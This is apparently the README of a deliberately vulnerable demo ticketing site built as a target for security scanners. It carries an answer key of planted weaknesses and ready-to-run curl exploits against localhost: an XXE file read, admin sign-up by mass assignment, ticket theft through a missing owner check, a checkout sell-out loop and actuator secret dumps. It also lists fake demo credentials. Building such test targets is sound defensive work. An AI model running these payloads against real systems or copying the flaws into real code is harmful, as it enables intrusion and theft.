# DumbTickets

> Front row, zero hassle.

DumbTickets is a **sample** event ticketing site built by Antihackers. It isn't a real business. Its security mistakes are there **on purpose** so the Antihackers scanners have something real to find in demos and new accounts.

Every event, artist, team, venue, fan, ticket, key and secret in this repo is fake. None of them works anywhere.

## Run it

Needs Java 17. Maven comes from the wrapper.

```bash
./mvnw spring-boot:run          # http://localhost:8081, every weakness on (LIVE_FLAWS=true)
./mvnw package
java -jar target/dumb-tickets-0.1.0.jar                    # public copy: live flaws off
LIVE_FLAWS=true java -jar target/dumb-tickets-0.1.0.jar    # scanner copy: live flaws on
```

The server binds to `127.0.0.1:8081`. Set `PORT` or `BIND_ADDRESS` to change that. Data lives in an in-memory H2 database and resets on every restart.

Demo accounts:

| Email | Password | Notes |
| --- | --- | --- |
| `pat.fanning@dumb.tickets` | `letmein123` | Fan with tickets to three events (one received as a transfer) |
| `jordan.rivera@dumb.tickets` | `tickets2026` | Fan with tickets to four events |
| `casey.morgan@dumb.tickets` | `casey-rules-77` | Fan selling tickets on resale |
| `box.office@dumb.tickets` | `Dumb0ps!2026` | Admin (Box Office, event import) |

Stack: Java 17, Spring Boot 2.6.1 (Web, Thymeleaf, Data JPA, Actuator), H2, Log4j 2.14.1, ZXing for QR codes. Photos were generated for this site; see `IMAGE_PROMPTS.md`.

## What's in the site

It's laid out like a big-brand ticketing site: a two-row royal-blue header (utility links, then Concerts, Sports, Arts & Theater, Comedy, Family and Cities tabs with mega menus), a location, date and keyword search bar, and a long dense footer.

- **Home:** rotating hero, category chips, Trending Now, Top Artists, gift card campaign, Coming Up Soon rows with date blocks and Find Tickets buttons, Browse by Category, Verified Resale, Explore Cities, Arts & Theater, Popular in the Pacific Northwest, Featured Venues, Fan Guarantee, Sell and Help promos.
- **Browse:** category pages with genre and city filters, ten city pages, artist and team pages, a venue directory and venue pages, and search results.
- **Event pages:** a filter bar (ticket count, max price, Standard and Verified Resale toggles, sort), a ticket listing next to an interactive seat map (hover for price, click a section to filter), Verified Resale listings, venue info and more dates.
- **Buying:** checkout with a hold timer and steps, order confirmation with QR tickets, Verified Resale purchases.
- **My Account:** My Tickets with QR codes and transfers, Order History, Transfers, Resale Listings, Settings.
- **Also:** Sell, Gift Cards, Help Center with articles, a door-staff ticket verification page and a Box Office admin page with the XML event import.

## Public copy vs scanner copy

Following the Dumb Demos ground rules, the weaknesses a stranger could abuse are behind `LIVE_FLAWS=true` (see `src/main/java/tickets/dumb/LiveFlaws.java`). The packaged jar starts with them off. `./mvnw spring-boot:run` turns them on for local testing (set in `pom.xml`).

- **Public copy:** no `LIVE_FLAWS`. Shows the static weaknesses only: headers, sitemap, sequential ticket codes, old dependencies and the committed secrets.
- **Scanner copy:** `LIVE_FLAWS=true`, reachable only from Antihackers scanner addresses.

| Weakness | `LIVE_FLAWS` off (public) | `LIVE_FLAWS=true` (scanner) |
| --- | --- | --- |
| Missing headers | On | On |
| Unreleased events in sitemap | On | On |
| Predictable QR codes (sequential, public `/t/{code}` page) | On | On |
| Old Log4j and other old packages | On (in the jar) | On |
| Hard-coded secrets | On (in the repo) | On |
| No checkout rate limit | Orders go through but don't use up inventory | Orders use up inventory, so a loop can sell out an event |
| Ticket transfer without owner check | Transfers turned off | Any ticket can be moved by ID |
| Mass assignment on sign-up | Sign-up turned off | `isAdmin=true` makes an admin |
| XXE on event import | Import turned off | External entities resolve |
| Actuator `/env` and `/heapdump` | 404 (only `/actuator/health` answers) | Public |

Log4j: version 2.14.1 is pinned so Dependencies and Exploit Tags flag Log4Shell, but the app never logs user input, sets `log4j2.formatMsgNoLookups=true` at startup and uses `%msg{nolookups}` in `log4j2-spring.xml`, so it can't be triggered.

## Planted weaknesses (answer key)

### Website

| Weakness | Where | Found by |
| --- | --- | --- |
| Predictable QR codes | Ticket codes are `DT` + (100000 + database ID): `DT100001`, `DT100002`, and so on (`TicketIssuer.codeFor`). The QR encodes `/t/{code}`, a public page that shows the event, seat and holder's name. | Full scan |
| Unreleased events in sitemap | `/sitemap.xml` lists every event, including four not yet on sale and not linked anywhere (`/events/the-loud-neighbors-second-night`, `/events/mild-sauce-stadium-summer`, `/events/possums-championship-series-game-1`, `/events/phantom-of-the-laundromat-national-tour`). | Site Crawl |
| No checkout rate limit | `POST /checkout` has no per-user, per-event or per-minute limit and trusts `quantity`; the 8-ticket limit exists only in the dropdown. With `LIVE_FLAWS=true`, a loop sells out a tier. | Focused scan |
| Ticket transfer without check | `POST /tickets/{id}/transfer` moves any ticket to the given account. It checks that you're signed in, never that you own the ticket. Needs `LIVE_FLAWS=true`. | Full scan |
| Missing headers | No `Content-Security-Policy`, `X-Content-Type-Options`, `X-Frame-Options` or `Strict-Transport-Security` (there's no Spring Security). | Quick check |

### Code

| Weakness | Where | Found by |
| --- | --- | --- |
| Old Log4j | `log4j-core` 2.14.1 pinned in `pom.xml` (`log4j2.version`), open to Log4Shell (CVE-2021-44228). | Dependencies, Exploit Tags |
| XXE | `service/EventImporter.java` uses a default `DocumentBuilderFactory` with `setExpandEntityReferences(true)`, so `<!ENTITY x SYSTEM "file:///...">` resolves. Reached from `POST /admin/events/import`. | Code Scan |
| Actuator endpoints exposed | `application.properties`: `management.endpoints.web.exposure.include=*`, `/heapdump` enabled and `keys-to-sanitize` overridden so `/actuator/env` shows the database password. | Code Scan, Code Audit |
| Predictable QR codes | `service/TicketIssuer.java`: `codeFor(ticketId)` returns `"DT" + (100000 + ticketId)`. | Code Audit |
| Transfers without owner check | `web/TicketController.java`, `transfer()`: loads the ticket by ID and reassigns it with no ownership check. | Code Audit |
| Mass assignment | `web/AccountController.java`, `register()`: `@ModelAttribute User user` binds the whole form onto the entity, `isAdmin` included, and saves it. | Code Audit |
| Hard-coded database password | `spring.datasource.password` in `src/main/resources/application.properties`, plus a commented production connection string with the same password. | Secrets |

Also present but not on the list: a fake payment key `TIXPAY_SECRET_KEY` in `service/PaymentGateway.java`, demo passwords stored in plain text, an old H2 (1.4.200) and Spring Boot (2.6.1), error pages that include exception messages (`server.error.include-message=always`), and a checkout that has no CSRF token.

## Try it

With `./mvnw spring-boot:run` running:

```bash
# Unreleased events
curl -s http://localhost:8081/sitemap.xml | grep second-night

# Guess a ticket code
curl -s http://localhost:8081/t/DT100005

# Mass assignment: sign up as an admin
curl -c jar.txt -d 'displayName=Mallory&email=mallory@example.com&password=x&isAdmin=true' http://localhost:8081/register
curl -b jar.txt -o /dev/null -w '%{http_code}\n' http://localhost:8081/admin

# XXE through the event import (as that admin)
printf '<!DOCTYPE e [<!ENTITY x SYSTEM "file:///etc/hosts">]><events><event><title>x</title><description>&x;</description></event></events>' > xxe.xml
curl -b jar.txt -F file=@xxe.xml http://localhost:8081/admin/events/import

# Take someone else's ticket
curl -b jar.txt -d 'recipientEmail=mallory@example.com' http://localhost:8081/tickets/1/transfer

# Buy out the floor
for i in $(seq 1 15); do curl -s -b jar.txt -o /dev/null -d 'tier=2&quantity=40' http://localhost:8081/checkout; done

# Actuator
curl -s http://localhost:8081/actuator/env | grep datasource.password
curl -s -o heap.hprof http://localhost:8081/actuator/heapdump
```
